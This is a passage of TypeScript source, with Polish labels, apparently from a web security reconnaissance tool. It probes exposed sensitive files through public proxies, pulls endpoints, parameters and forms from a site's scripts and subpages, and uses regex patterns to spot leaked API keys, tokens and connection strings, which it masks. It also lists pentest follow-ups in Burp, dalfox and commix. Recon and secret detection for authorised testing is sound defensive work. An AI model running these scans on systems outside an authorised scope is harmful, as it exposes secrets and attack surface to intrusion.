    path: "/crossdomain.xml", severity: "low", title: "Publiczny crossdomain.xml (Adobe Flash)",
    re: /<cross-domain-policy[\s>]|allow-access-from/i,
    why: "Permisywny crossdomain.xml (allow-access-from domain=\"*\") pozwala stronom zewnętrznym odczytywać odpowiedzi z domeny (historyczny wektor, nadal istotny przy starych klientach).",
    action: "Usuń plik, jeśli nie jest używany, lub ogranicz allow-access-from do zaufanych domen.",
  },
];
function redactExposureSnippet(text: string): string {
  let out = text.replace(/\s+/g, " ").trim();
  out = out.replace(/(\b[A-Z][A-Z0-9_]*(?:KEY|SECRET|TOKEN|PASSWORD|PASS|CREDENTIALS?)\s*=\s*)(["']?)([^\s"'&;]{3,})(\2)/g, (_m, p1: string, q: string) => `${p1}${q}[ZREDAGOWANO]${q}`);
  out = out.replace(/((?:password|passwd|pwd|secret|token|api[_-]?key|apikey|auth|private[_-]?key|access[_-]?key|client[_-]?secret|db_password|db_username|database_url|app_key|jwt_secret|aws_secret_access_key|_authtoken)\s*[:=]\s*)(["']?)([^\s"'&;]{3,})(\2)/gi, (_m, p1: string, q: string) => `${p1}${q}[ZREDAGOWANO]${q}`);
  out = out.replace(/\b(AKIA|ASIA)[0-9A-Z]{16}\b/g, "$1[ZREDAGOWANO]");
  out = out.replace(/\b(gh[pousr]_)[A-Za-z0-9]{20,}\b/g, "$1[ZREDAGOWANO]");
  out = out.replace(/\b(sk_(?:live|test)_)[A-Za-z0-9]{10,}\b/g, "$1[ZREDAGOWANO]");
  out = out.replace(/eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}/g, "[JWT-ZREDAGOWANO]");
  out = out.replace(/(-----BEGIN [A-Z ]*PRIVATE KEY-----)[\s\S]*?(-----END [A-Z ]*PRIVATE KEY-----)/g, "$1[ZREDAGOWANO]$2");
  out = out.replace(/((?:https?|ftp|redis|mysql|postgres(?:ql)?|mongodb(?:\+srv)?):\/\/[^:@/\s]+:)[^@/\s]+@/gi, "$1[ZREDAGOWANO]@");
  return out.slice(0, 320);
}
async function addExposureIntel(hostname: string, facts: Facts, out: Card[]): Promise<void> {
  const host = hostname.replace(/^https?:\/\//i, "").replace(/\/.*$/, "").replace(/:\d+$/, "");
  let origin = `https://${host}`;
  try { if (facts.httpFinalUrl) origin = new URL(facts.httpFinalUrl).origin; } catch {}
  if (!host) return;
  const isHtml = (body: string) => /^\s*<(?:!doctype\s+html|html|head|body)/i.test(body.slice(0, 500));
  const results = await mapLimit(EXPOSURE_PROBES, 10, async item => {
    const url = `${origin}${item.path}`;
    const hit = await fetchProxiedMatch(url, body => (!item.rejectHtml || !isHtml(body)) && item.re.test(body), 4000, item.maxBytes || 98_304);
    if (!hit) return null;
    const m = item.re.exec(hit.body);
    const start = Math.max(0, (m?.index ?? 0) - 40);
    const snippet = redactExposureSnippet(hit.body.slice(start, start + 360));
    const exposure: Exposure = {
      path: item.path, severity: item.severity, title: item.title,
      evidence: snippet || "(treść rozpoznana przez walidator)",
      why: item.why, action: item.action,
      source: `${hit.source} · walidator treści (proxy nie ujawnia wiarygodnie statusu HTTP)`,
    };
    return exposure;
  });
  const exposures = results.filter((x): x is Exposure => Boolean(x))
    .sort((a, b) => SEVERITY_RANK[a.severity] - SEVERITY_RANK[b.severity] || a.path.localeCompare(b.path));
  if (!exposures.length) return;
  facts.exposures = exposures;
  const sevLabel: Record<Exposure["severity"], string> = { critical: "🔴 krytyczny", high: "🟠 wysoki", medium: "🟡 średni", low: "🔵 niski" };
  const rows: Row[] = [
    { k: "Zakres", v: `Sprawdzono ${EXPOSURE_PROBES.length} wrażliwych ścieżek na ${origin} przez darmowe proxy CORS (AllOrigins RAW / Codetabs) z limitem czasu 4 s i odczytu ~96 KB. Wynik pojawia się tylko wtedy, gdy treść pasuje do walidatora artefaktu — odrzucamy typowe strony 404 i SPA fallback. Proxy nie ujawnia wiarygodnie kodu statusu, dlatego potwierdź ręcznie (curl/Burp).` },
  ];
  for (const e of exposures) {
    rows.push({
      k: `${sevLabel[e.severity]} · ${e.path} — ${e.title}`,
      v: `Dowód (fragment pasujący do walidatora, sekrety zredagowane): ${e.evidence}\nDlaczego to ważne: ${e.why}\nCo zrobić: ${e.action}\nŹródło: ${e.source}`,
    });
  }
  rows.push({
    k: "Jak potwierdzić bezpiecznie",
    v: [
      `1. Potwierdź w Burp Repeaterze lub poleceniem: curl -skI ${origin}<ścieżka> — obejrzyj status, nagłówki i typ treści.`,
      "2. Nie pobieraj hurtowo baz, backupów ani danych osobowych — wystarczy pierwszy nagłówek i krótki zredagowany fragment jako dowód.",
      "3. Publiczne proxy może zwrócić odpowiedź z cache lub inny wariant treści — potwierdź bezpośrednio na celu w zakresie RoE.",
      "4. Prawdziwe sekrety: natychmiast rotuj klucze, usuń plik z serwera oraz z historii repozytorium i sprawdź logi użycia.",
      `5. Testuj też warianty ścieżek (np. /.git/config, /.env.bak, /actuator/heapdump, /swagger-ui.html) tylko po potwierdzeniu, że należą do celu i są w zakresie.`,
    ].join("\n"),
  });
  out.push({ title: "🚨 Ujawnione wrażliwe ścieżki / pliki (walidacja treści)", rows });
}
function collectSecretsFromText(text: string, limit = 12): string[] {
  const found: string[] = [];
  const mask = (s: string) => s.length <= 10 ? `${s.slice(0, 2)}…${s.slice(-2)}` : `${s.slice(0, 5)}…${s.slice(-4)}`;
  const patterns: Array<[RegExp, string]> = [
    [/AKIA[0-9A-Z]{16}/g, "AWS Access Key ID"],
    [/ASIA[0-9A-Z]{16}/g, "AWS STS Access Key ID"],
    [/AIza[0-9A-Za-z_-]{35}/g, "Google API key"],
    [/gh[pousr]_[A-Za-z0-9]{36,}/g, "GitHub token"],
    [/xox[baprs]-[A-Za-z0-9-]{10,}/g, "Slack token"],
    [/sk_live_[0-9A-Za-z]{16,}/g, "Stripe live secret key"],
    [/sk_test_[0-9A-Za-z]{16,}/g, "Stripe test secret key"],
    [/eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}/g, "JWT token"],
    [/-----BEGIN (?:RSA |EC |OPENSSH |DSA )?PRIVATE KEY-----/g, "klucz prywatny"],
    [/mongodb(?:\+srv)?:\/\/[^\s"'<>]{10,}/gi, "connection string MongoDB"],
    [/postgres(?:ql)?:\/\/[^\s"'<>]{10,}/gi, "connection string PostgreSQL"],
    [/mysql:\/\/[^\s"'<>]{10,}/gi, "connection string MySQL"],
    [/redis:\/\/[^\s"'<>]{8,}/gi, "connection string Redis"],
  ];
  for (const [re, label] of patterns) {
    for (const m of text.matchAll(re)) {
      if (found.length >= limit) return found;
      found.push(`${label}: ${mask(String(m[0]))}`);
    }
  }
  const generic = /(?:api[_-]?key|secret[_-]?key|access[_-]?token|auth[_-]?token|client[_-]?secret|password)\s*[:=]\s*["'`]([A-Za-z0-9_\-./+]{12,})["'`]/gi;
  for (const m of text.matchAll(generic)) {
    if (found.length >= limit) break;
    const token = String(m[1] || "");
    if (found.some(s => s.includes(mask(token)))) continue;
    found.push(`potencjalny sekret (${String(m[0]).split(/[:=]/)[0].trim()}): ${mask(token)}`);
  }
  return found;
}
function extractJsEndpoints(body: string): string[] {
  const set = new Set<string>();
  for (const m of body.matchAll(/(?:fetch|axios(?:\.(?:get|post|put|delete|patch))?|\.open)\s*\(\s*["'`]([^"'`\s]{2,200})["'`]/g)) set.add(m[1]);
  for (const m of body.matchAll(/["'`](\/(?:api|v\d|graphql|rest|admin|internal|auth|oauth|upload|download|users?|account|accounts|config|debug|files?|images?|search|login|logout|register|reset|orders?|payments?|webhooks?|health|metrics|actuator|invite|export|import)\/[^"'`\s<>]{1,160})["'`]/gi)) set.add(m[1]);
  for (const m of body.matchAll(/(?:baseURL|baseUrl|apiUrl|apiURL|api_url|endpoint|url|path)\s*[:=]\s*["'`](\/[^"'`\s<>]{1,160})["'`]/g)) set.add(m[1]);
  return Array.from(set).filter(s => s && s.length <= 200 && !/^\/\/(?:www\.)?(?:w3|schemas)/i.test(s)).slice(0, 80);
}
function extractJsParams(body: string): string[] {
  const set = new Set<string>();
  for (const m of body.matchAll(/[?&]([a-zA-Z_][\w.-]{1,30})=/g)) set.add(m[1]);
  for (const m of body.matchAll(/(?:searchParams|params|query)\.(?:get|set|append|has|delete)\(\s*["']([^"']{1,40})["']/g)) set.add(m[1]);
  return Array.from(set).filter(s => Boolean(s)).slice(0, 60);
}
function extractJsLibs(body: string): Array<{ name: string; version?: string; category: string }> {
  const defs: Array<[RegExp, string, string]> = [
    [/jQuery\s+v?(\d+\.\d+(?:\.\d+)?)/i, "jQuery", "Biblioteka JS"],
    [/Vue(?:\.js)?\s+v?(\d+\.\d+(?:\.\d+)?)/i, "Vue.js", "Framework JS"],
    [/Angular(?:JS)?\s+v?(\d+\.\d+(?:\.\d+)?)/i, "Angular", "Framework JS"],
    [/React(?:DOM)?[\/@\s-]v?(\d+\.\d+(?:\.\d+)?)/i, "React", "Framework JS"],
    [/bootstrap[.\-/]v?(\d+\.\d+(?:\.\d+)?)/i, "Bootstrap", "Biblioteka CSS"],
    [/lodash[.\-/]v?(\d+\.\d+(?:\.\d+)?)/i, "Lodash", "Biblioteka JS"],
    [/moment[.\-/]v?(\d+\.\d+(?:\.\d+)?)/i, "Moment.js", "Biblioteka JS"],
    [/axios[.\-/]v?(\d+\.\d+(?:\.\d+)?)/i, "Axios", "Biblioteka JS"],
    [/next(?:@|[-/])v?(\d+\.\d+(?:\.\d+)?)/i, "Next.js", "Framework JS"],
    [/svelte(?:@|[-/])v?(\d+\.\d+(?:\.\d+)?)/i, "Svelte", "Framework JS"],
    [/d3[.\-/]v?(\d+\.\d+(?:\.\d+)?)/i, "D3.js", "Wizualizacja"],
    [/three[.\-/]v?(\d+\.\d+(?:\.\d+)?)/i, "Three.js", "Wizualizacja"],
    [/chart(?:\.js)?[.\-/]v?(\d+\.\d+(?:\.\d+)?)/i, "Chart.js", "Wizualizacja"],
  ];
  const out: Array<{ name: string; version?: string; category: string }> = [];
  for (const [re, name, category] of defs) {
    const m = re.exec(body);
    if (m) out.push({ name, version: extractVersion(m[1]), category });
  }
  return out;
}
/** Bounded analiza same-origin plików JS i podstron: endpointy, parametry, biblioteki, source maps, sekrety, formularze. */
async function addPageDeepIntel(facts: Facts, out: Card[], originUsed: string, rootBody: string): Promise<void> {
  const pi = facts.pageInfo;
  if (!pi) return;
  let origin = originUsed || `https://${facts.hostname || facts.ip || ""}`;
  try { if (facts.httpFinalUrl) origin = new URL(facts.httpFinalUrl).origin; else if (originUsed) origin = new URL(originUsed).origin; } catch {}
  const host = (facts.hostname || "").toLowerCase();
  const absolute = (value: string) => { try { return new URL(value, origin).toString(); } catch { return ""; } };
  const sameHost = (value: string) => { try { const h = new URL(value).hostname.toLowerCase(); return !!host && (h === host || h.endsWith(`.${host}`)); } catch { return false; } };
  const isHtmlBody = (body: string) => /^\s*(?:<!doctype\s+html|<html|<head|<body)/i.test(body.slice(0, 500));
  const endpointSet = new Set(pi.endpoints || []);
  const paramSet = new Set(pi.params || []);
  for (const u of [...(pi.internalLinks || []), ...(pi.assets || [])]) {
    try { const url = new URL(u); url.searchParams.forEach((_v, k) => { if (k && paramSet.size < 100) paramSet.add(k.slice(0, 40)); }); } catch { /* ignore */ }
  }
  const libSet = new Set<string>();
  const libTechs: Array<{ name: string; version?: string; category: string }> = [];

  const jsUrls = uniq((pi.assets || []).map(absolute).filter(u => u && sameHost(u) && /\.m?js(?:$|[?#])/i.test(u))).slice(0, 6);
  const jsFetch = await mapLimit(jsUrls, 4, async url => {
    const hit = await fetchProxiedMatch(url, body => !isHtmlBody(body) && /(?:function|=>|\bvar\s+|\bconst\s+|\blet\s+|window\.|document\.|module\.exports|import\s|export\s)/.test(body.slice(0, 8000)), 6000, 300_000);
    return { url, hit };
  });
  const jsFiles: NonNullable<PageInfo["jsFiles"]> = [];
  const jsSecrets: string[] = [];
  for (const { url, hit } of jsFetch) {
    if (!hit) continue;
    const body = hit.body;
    const endpoints = extractJsEndpoints(body);
    const params = extractJsParams(body);
    for (const e of endpoints) if (!endpointSet.has(e) && endpointSet.size < 120) endpointSet.add(e);
    for (const p of params) if (paramSet.size < 100) paramSet.add(p);
    const libs = extractJsLibs(body);
    for (const lib of libs) { libSet.add(`${lib.name}${lib.version ? ` ${lib.version}` : ""}`); libTechs.push(lib); }
    const maps = uniq(Array.from(body.matchAll(/sourceMappingURL=([^\s*"']+)/g)).map(m => { try { return new URL(m[1], url).toString(); } catch { return m[1]; } })).slice(0, 5);
    if (maps.length) pi.sourceMaps = uniq([...(pi.sourceMaps || []), ...maps]).slice(0, 20);
    const secrets = collectSecretsFromText(body, 8);
    const jsName = url.split("/").pop()?.split("?")[0] || url;
    jsSecrets.push(...secrets.map(s => `${s} (JS: ${jsName})`));
    jsFiles.push({ url, bytes: body.length, endpoints: endpoints.length, params: params.length, libs: uniq(libs.map(l => `${l.name}${l.version ? ` ${l.version}` : ""}`)), sourceMaps: maps, secrets: secrets.length });
  }
  for (const lib of libTechs) addTech(facts, { name: lib.name, version: lib.version, category: lib.category, source: "JS · analiza treści pliku" });

  const seenPaths = new Set<string>();
  const subCandidates = (pi.internalLinks || []).map(absolute).filter(u => {
    if (!u || !sameHost(u)) return false;
    try {
      const x = new URL(u);
      if (x.protocol !== "https:" && x.protocol !== "http:") return false;
      const p = x.pathname;
      if (!p.startsWith("/")) return false;
      if (/\.(?:png|jpe?g|gif|svg|webp|ico|css|js|mjs|map|pdf|zip|rar|7z|gz|tar|sql|bak|old|woff2?|ttf|eot|mp4|mp3|avi|mov|docx?|xlsx?|pptx?)$/i.test(p)) return false;
      if (/^\/(?:logout|signout|log-out|sign-out|cart|checkout)(?:\/|$)/i.test(p)) return false;
      if (seenPaths.has(p)) return false;
      seenPaths.add(p);
      return true;
    } catch { return false; }
  }).slice(0, 4);
  const rootSig = (rootBody || facts.rootHtmlSig || "").trim().slice(0, 400);
  const subFetch = await mapLimit(subCandidates, 3, async url => {
    const hit = await fetchProxiedMatch(url, body => (!rootSig || body.trim().slice(0, 400) !== rootSig) && /<html|<!doctype\s+html|<body|<form/i.test(body.slice(0, 2500)), 5500, 200_000);
    return { url, hit };
  });
  const subpages: NonNullable<PageInfo["subpages"]> = [];
  const subFormFindings: string[] = [];
  for (const { url, hit } of subFetch) {
    if (!hit) continue;
    const parsed = new DOMParser().parseFromString(hit.body, "text/html");
    const title = parsed.title.replace(/\s+/g, " ").trim().slice(0, 180) || undefined;
    const subPath = (() => { try { const x = new URL(url); return x.pathname + x.search; } catch { return url; } })();
    const forms = Array.from(parsed.querySelectorAll("form"));
    let formsWithPassword = 0;
    forms.slice(0, 20).forEach((form, fi) => {
      const method = (form.getAttribute("method") || "GET").toUpperCase();
      const action = form.getAttribute("action") || "";
      const inputNames = Array.from(form.querySelectorAll("input, textarea, select")).map(i => (i.getAttribute("name") || "").trim()).filter(Boolean);
      for (const n of inputNames) if (paramSet.size < 100) paramSet.add(n.toLowerCase().slice(0, 40));
      const hiddenNames = Array.from(form.querySelectorAll('input[type="hidden"]')).map(i => (i.getAttribute("name") || "").toLowerCase()).filter(Boolean);
      const hasPassword = !!form.querySelector('input[type="password" i]');
      if (hasPassword) formsWithPassword++;
      const csrf = hiddenNames.filter(n => /csrf|xsrf|token|authenticity|nonce|_token|__requestverification/i.test(n));
      const bits = [`[${subPath}] #${fi + 1} ${method} ${action || "(bieżący URL)"}`];
      if (hasPassword) bits.push("pole hasła");
      if (hiddenNames.length) bits.push(`hidden: ${hiddenNames.slice(0, 6).join(", ")}`);
      if (hasPassword && !csrf.length) bits.push("⚠️ brak widocznego tokenu CSRF w hidden");
      if (method === "GET" && hasPassword) bits.push("⚠️ formularz hasła metodą GET");
      if (action && /^http:\/\//i.test(action) && origin.startsWith("https://")) bits.push("⚠️ action po HTTP");
      subFormFindings.push(bits.join(" · "));
    });
    const inputs = parsed.querySelectorAll("input, textarea, select").length;
    const inlineText = Array.from(parsed.querySelectorAll("script:not([src])")).map(s => s.textContent || "").join("\n");
    let addedEndpoints = 0;
    for (const e of extractJsEndpoints(inlineText)) if (!endpointSet.has(e) && endpointSet.size < 120) { endpointSet.add(e); addedEndpoints++; }
    for (const p of extractJsParams(inlineText)) if (paramSet.size < 100) paramSet.add(p);
    for (const el of Array.from(parsed.querySelectorAll("script[src], link[href]"))) {
      const ref = el.getAttribute("src") || el.getAttribute("href") || "";
      const abs = absolute(ref);
      if (abs && sameHost(abs) && pi.assets.length < 120 && !pi.assets.includes(abs)) pi.assets.push(abs);
    }
    const comments = Array.from(hit.body.matchAll(/<!--([\s\S]*?)-->/g)).map(m => m[1].replace(/\s+/g, " ").trim())
      .filter(t => t.length >= 6 && t.length <= 300 && /todo|fixme|hack|xxx|internal|staging|debug|admin|password|api|dev\b|remove|secret|token/i.test(t)).slice(0, 4);
    if (comments.length) pi.comments = uniq([...pi.comments, ...comments]).slice(0, 16);
    const emails = uniq((hit.body.match(/[A-Z0-9._%+-]+@[A-Z0-9.-]+\.[A-Z]{2,}/gi) || []).map(e => e.toLowerCase())).filter(e => !/\.(?:png|jpe?g|gif|svg|webp|css|js)$/i.test(e)).slice(0, 6);
    if (emails.length) pi.emails = uniq([...pi.emails, ...emails]).slice(0, 24);
    subpages.push({ url, title, forms: forms.length, passwordForms: formsWithPassword, inputs, endpoints: addedEndpoints });
  }

  const beforeEndpoints = new Set(pi.endpoints || []);
  pi.endpoints = Array.from(endpointSet).slice(0, 120);
  const newEndpoints = pi.endpoints.filter(e => !beforeEndpoints.has(e));
  pi.params = Array.from(paramSet).slice(0, 100);
  pi.jsFiles = jsFiles;
  pi.jsLibraries = Array.from(libSet);
  pi.subpages = subpages;
  if (jsSecrets.length) facts.htmlSecrets = uniq([...(facts.htmlSecrets || []), ...jsSecrets.map(s => s.slice(0, 220))]).slice(0, 40);
  if (subFormFindings.length) facts.formFindings = uniq([...(facts.formFindings || []), ...subFormFindings]);
  if (subpages.length) {
    pi.forms += subpages.reduce((n, s) => n + s.forms, 0);
    pi.passwordForms += subpages.reduce((n, s) => n + s.passwordForms, 0);
    pi.inputs = (pi.inputs || 0) + subpages.reduce((n, s) => n + s.inputs, 0);
  }
  if (!jsFiles.length && !subpages.length && !newEndpoints.length) return;
  const rows: Row[] = [];
  if (jsFiles.length) {
    rows.push({
      k: `Przeanalizowane pliki JS (${jsFiles.length}, same-origin)`,
      v: jsFiles.map(f => `${f.url}\n  ${Math.round(f.bytes / 1024)} KB · endpointy: ${f.endpoints} · parametry: ${f.params} · sekrety: ${f.secrets}${f.libs.length ? ` · biblioteki: ${f.libs.join(", ")}` : ""}${f.sourceMaps.length ? ` · sourceMappingURL: ${f.sourceMaps.join(", ")}` : ""}`).join("\n"),
    });
  }
  if (newEndpoints.length) rows.push({
    k: `Nowe endpointy / API z JS i podstron (${newEndpoints.length})`,
    v: `${newEndpoints.slice(0, 60).join("\n")}\n→ Sprawdź autoryzację per obiekt (IDOR/BOLA), walidację parametrów i ukryte metody; w Burpie przenieś te żądania do Repeatera i porównaj na dwóch kontach testowych (Autorize).`,
  });
  if (pi.params?.length) rows.push({
    k: `Parametry (query/JS/formularze) — łącznie ${pi.params.length}`,
    v: `${pi.params.slice(0, 80).join(", ")}\n→ Kandydaci do testów: SQLi/XSS/SSRF/NoSQLi (parametry z JS), mass assignment (ukryte pola formularzy), otwarte przekierowania (url/next/return), IDOR (id/user/order).`,
  });
  if (libSet.size) rows.push({
    k: "Biblioteki JS z wersją (z treści plików)",
    v: `${Array.from(libSet).slice(0, 30).join(", ")}\n→ Stare wersje bibliotek frontendowych mają znane CVE; porównaj z NVD/OSV/Retire.js.`,
  });
  if (jsSecrets.length) rows.push({
    k: "🔑 Potencjalne sekrety w plikach JS (zredagowane)",
    v: `${uniq(jsSecrets).length} wartości:\n${uniq(jsSecrets).slice(0, 12).join("\n")}\n→ Zweryfikuj ręcznie i rotuj prawdziwe klucze; nie używaj cudzych sekretów.`,
  });
  if (subpages.length) {
    rows.push({
      k: `Przeanalizowane podstrony (${subpages.length}, ten sam origin)`,
      v: subpages.map(s => `${s.url}${s.title ? ` — „${s.title}”` : ""} · formularze: ${s.forms}${s.passwordForms ? ` (z hasłem: ${s.passwordForms})` : ""} · pola: ${s.inputs} · nowe endpointy: ${s.endpoints}`).join("\n"),
    });
    if (subFormFindings.length) rows.push({
      k: "Formularze znalezione na podstronach",
      v: `${subFormFindings.slice(0, 20).join("\n")}\n→ Zweryfikuj CSRF, metodę POST dla haseł, walidację serwerową i action (brak wycieku do obcego hosta).`,
    });
  }
  rows.push({
    k: "Pentester — co z tym zrobić w Burp / Kali",
    v: [
      "1. Site map: dodaj wszystkie endpointy z JS i podstron do Scope; przejrzyj odpowiedzi (200/401/403) i porównaj z ruchem przeglądarki.",
      "2. Autoryzacja: Repeater + BApp Autorize — sesja A na zasoby B (IDOR/BOLA); sprawdź też brak tokenu (test wymuszenia uwierzytelnienia) i metody zapisu tylko w RoE.",
      "3. Parametry: dla każdego parametru z JS/formularza sprawdź walidację i typ; do XSS użyj dalfox, do wstrzyknięć poleceń commix (tylko na kopii/URL z parametrem z Burpa, w RoE).",
      "4. Sekrety/source maps: pobierz .map z HTTP history, przeszukaj gitleaks/trufflehog; prawdziwe klucze rotuj natychmiast.",
      "5. Podstrony: sprawdź formularze (CSRF, GET z hasłem, action na HTTP/obcy host) i nowe endpointy; nie fuzzuj agresywnie — katana/ffuf tylko z niskim limitem żądań i wyłącznie w zakresie.",
    ].join("\n"),
  });
  out.push({ title: "🧬 JS i podstrony — głęboka analiza (endpointy, parametry, biblioteki, sekrety)", rows });
}
async function addHttpHeadersIntel(hostname: string | undefined, ip: string, facts: Facts, out: Card[]): Promise<void> {
  // Źródła bez kluczy API: HackerTarget HTTP Headers (status + nagłówki + przekierowania),
  // AllOrigins RAW / Codetabs Proxy (treść strony do analizy HTML, limit odczytu 512 KB).
  const authority = hostname || (ip.includes(":") ? `[${ip}]` : ip);
  const candidates = [`https://${authority}`, `http://${authority}`];
  let used = "", failure = "Nie udało się pobrać nagłówków ani treści strony z bezpłatnych źródeł bez kluczy (HackerTarget/AllOrigins/Codetabs).";
  let finalStatus = "", headers: Record<string, string[]> = {};
  let pageBody = "";
  let usedHackerTarget = false;
  let fallbackRedirects: string[] = [];
  const sourceParts: string[] = [];
  const htUsable = (txt: string | null) => !!txt && !/^(?:error|api count exceeded|valid key required|too many|quota|invalid)/i.test(txt.trim());
  const applyHtText = (htText: string): boolean => {
    const blocks = parseHttpHeaderBlocks(htText);
    const finalBlock = blocks[blocks.length - 1];
    if (!finalBlock || !Object.keys(finalBlock.headers).length) return false;
    headers = { ...finalBlock.headers };
    finalStatus = finalBlock.status;
    usedHackerTarget = true;
    sourceParts.push("HackerTarget HTTP Headers");
    fallbackRedirects = blocks.slice(0, -1).map(block => {
      const location = block.headers.location?.[0];
      return `${block.status}${location ? ` → ${location}` : ""}`;
    });
    if (fallbackRedirects.length) facts.httpRedirects = fallbackRedirects;
    return true;
  };
  const htTexts = await Promise.all([candidates[0], candidates[1]].map(qstr => getText(`https://api.hackertarget.com/httpheaders/?q=${encodeURIComponent(qstr)}`, 8_000).catch(() => null)));
  let htApplied = false;
  for (let hi = 0; hi < htTexts.length && !htApplied; hi++) { const t = htTexts[hi]; if (htUsable(t) && applyHtText(t as string)) { used = candidates[hi]; htApplied = true; } }
  if (!htApplied) {
    const bareText = await getText(`https://api.hackertarget.com/httpheaders/?q=${encodeURIComponent(authority)}`, 8_000).catch(() => null);
    if (htUsable(bareText) && applyHtText(bareText as string)) { used = candidates[0]; htApplied = true; }
    else failure = bareText ? "HackerTarget nie zwrócił nagłówków (limit zapytań lub brak odpowiedzi)." : "Nie udało się połączyć z HackerTarget.";
  }
  for (const candidate of used ? [used, ...candidates.filter(c => c !== used)] : candidates) {
    let foundHtml = false;
    const bodyResults = await Promise.all([`https://api.allorigins.win/raw?url=${encodeURIComponent(candidate)}`, `https://api.codetabs.com/v1/proxy?quest=${encodeURIComponent(candidate)}`].map(async bodyUrl => {
      try {
        const resp = await fetchWithTimeout(bodyUrl, 7_000, { method: "GET", credentials: "omit", headers: { Accept: "text/html,application/xhtml+xml;q=0.9,*/*;q=0.5" } });
        if (!resp.ok) { await resp.body?.cancel().catch(() => {}); return null; }
        const body = await readResponsePrefix(resp, 524_288);
        return body ? { bodyUrl, body } : null;
      } catch { return null; }
    }));
    const htmlHit = bodyResults.find(r => r && /<html|<!doctype\s+html|<head|<body/i.test(r.body.slice(0, 2000)));
    const anyBody = htmlHit || bodyResults.find(Boolean);
    if (anyBody) {
      pageBody = anyBody.body;
      const bs = anyBody.bodyUrl.includes("allorigins") ? "AllOrigins RAW" : "Codetabs Proxy";
      if (!sourceParts.includes(bs)) sourceParts.push(bs);
      foundHtml = !!htmlHit;
    }
    if (foundHtml) break;
  }
  if (!finalStatus && pageBody) { finalStatus = "nieznany (pobrano tylko treść strony)"; used ||= candidates[0]; }
  const headerSourceLabel = uniq(sourceParts).join(" + ") || "HackerTarget HTTP Headers";

  if (!used || !finalStatus) {
    out.push({ title: "🧩 Nagłówki HTTP / aplikacja", rows: [
      { k: "Wynik", v: "Nie udało się pobrać nagłówków odpowiedzi HTTP." },
      { k: "Przyczyna", v: failure },
      { k: "Sprawdzane adresy", v: candidates.join(" · ") },
      { k: "Źródło", v: "HackerTarget HTTP Headers (nagłówki) + AllOrigins RAW / Codetabs Proxy (treść strony) — bez kluczy API" },
      { k: "Dodatkowe źródło", v: "Codetabs Proxy — zapasowe pobranie treści strony, gdy AllOrigins RAW nie odpowiada" },
    ] });
    return;
  }
  const values = (key: string) => headers[key.toLowerCase()] || [];
  const first = (key: string) => values(key)[0];
  const cookies = values("set-cookie");
  facts.httpHeaders = headers;
  facts.headerSource = headerSourceLabel;
  const allowedMethods = uniq(values("allow").flatMap(value => value.split(/[\s,]+/).map(method => method.trim().toUpperCase()).filter(Boolean)));
  if (allowedMethods.length) facts.httpMethods = uniq([...(facts.httpMethods || []), ...allowedMethods]);
  const contentType = first("content-type") || "";
  const htmlDoc = /html|xhtml/i.test(contentType) || /<html|<!doctype\s+html/i.test(pageBody.slice(0, 500));
  let htmlTitle = "", generator = "";
  const pageInfo: PageInfo = {
    forms: 0, passwordForms: 0, scripts: 0, iframes: 0,
    comments: [], emails: [], endpoints: [], assets: [], internalLinks: [], externalLinks: [],
  };
  const sriIssues: string[] = [];
  const mixedContent: string[] = [];
  const formFindings: string[] = [];
  const pageFindings: string[] = [];
  const htmlSecrets: string[] = [];
  const maskSecret = (s: string) => s.length <= 10 ? `${s.slice(0, 2)}…${s.slice(-2)}` : `${s.slice(0, 5)}…${s.slice(-4)}`;
  if (htmlDoc && pageBody) {
    const parsedHtml = new DOMParser().parseFromString(pageBody, "text/html");
    htmlTitle = parsedHtml.title.replace(/\s+/g, " ").trim().slice(0, 240);
    const metaMap = new Map<string, string>();
    for (const tag of Array.from(parsedHtml.querySelectorAll("meta"))) {
      const key = (tag.getAttribute("name") || tag.getAttribute("property") || tag.getAttribute("http-equiv") || "").toLowerCase().trim();
      const content = tag.getAttribute("content")?.replace(/\s+/g, " ").trim();
      if (key && content && !metaMap.has(key)) metaMap.set(key, content);
    }
    pageInfo.description = metaMap.get("description") || metaMap.get("og:description");
    pageInfo.keywords = metaMap.get("keywords");
    pageInfo.robots = metaMap.get("robots") || metaMap.get("googlebot");
    pageInfo.theme = metaMap.get("theme-color");
    pageInfo.ogTitle = metaMap.get("og:title");
    pageInfo.ogImage = metaMap.get("og:image");
    pageInfo.lang = parsedHtml.documentElement.lang?.trim() || metaMap.get("content-language");
    pageInfo.viewport = metaMap.get("viewport");
    const canonical = parsedHtml.querySelector('link[rel="canonical"]')?.getAttribute("href") || "";
    pageInfo.canonical = canonical.slice(0, 300);
    const icon = parsedHtml.querySelector('link[rel~="icon" i]')?.getAttribute("href") || "";
    pageInfo.icon = icon.slice(0, 300);
    generator = metaMap.get("generator") || "";
    if (htmlTitle && !facts.httpTitle) facts.httpTitle = htmlTitle;
    if (generator) {
      const versioned = /^(.+?)\s+v?(\d+(?:\.\d+){0,4}(?:[-+~][\w.-]+)?)$/i.exec(generator);
      const productName = (versioned?.[1] || generator).trim();
      addTech(facts, { name: productName, version: versioned?.[2], category: "CMS / generator", source: `HTML · meta generator: ${generator}` });
    }
    pageInfo.forms = parsedHtml.querySelectorAll("form").length;
    pageInfo.passwordForms = parsedHtml.querySelectorAll('form input[type="password" i], input[type="password" i]').length;
    pageInfo.scripts = parsedHtml.querySelectorAll("script").length;
    pageInfo.iframes = parsedHtml.querySelectorAll("iframe").length;
    const origin = `https://${authority}`;
    const hostKey = (hostname || "").toLowerCase();
    const isInternalUrl = (value: string) => {
      try {
        const u = new URL(value, origin);
        if (!/^https?:$/.test(u.protocol)) return false;
        const h = u.hostname.toLowerCase();
        return !!hostKey && (h === hostKey || h.endsWith(`.${hostKey}`));
      } catch { return false; }
    };
    const absolute = (value: string) => {
      try { return new URL(value, origin).toString(); } catch { return ""; }
    };
    const linkRefs = Array.from(parsedHtml.querySelectorAll("a[href]")).map(a => a.getAttribute("href") || "").filter(Boolean);
    const resolvedLinks = uniq(linkRefs.map(absolute).filter(Boolean));
    pageInfo.internalLinks = resolvedLinks.filter(isInternalUrl).slice(0, 60);
    pageInfo.externalLinks = resolvedLinks.filter(u => !isInternalUrl(u)).slice(0, 60);
    const assetSet = new Set<string>();
    for (const el of Array.from(parsedHtml.querySelectorAll("script[src], link[href]"))) {
      const ref = el.getAttribute("src") || el.getAttribute("href") || "";
      if (!ref) continue;
      const abs = absolute(ref);
      if (abs) assetSet.add(abs);
    }
    pageInfo.assets = Array.from(assetSet).slice(0, 80);
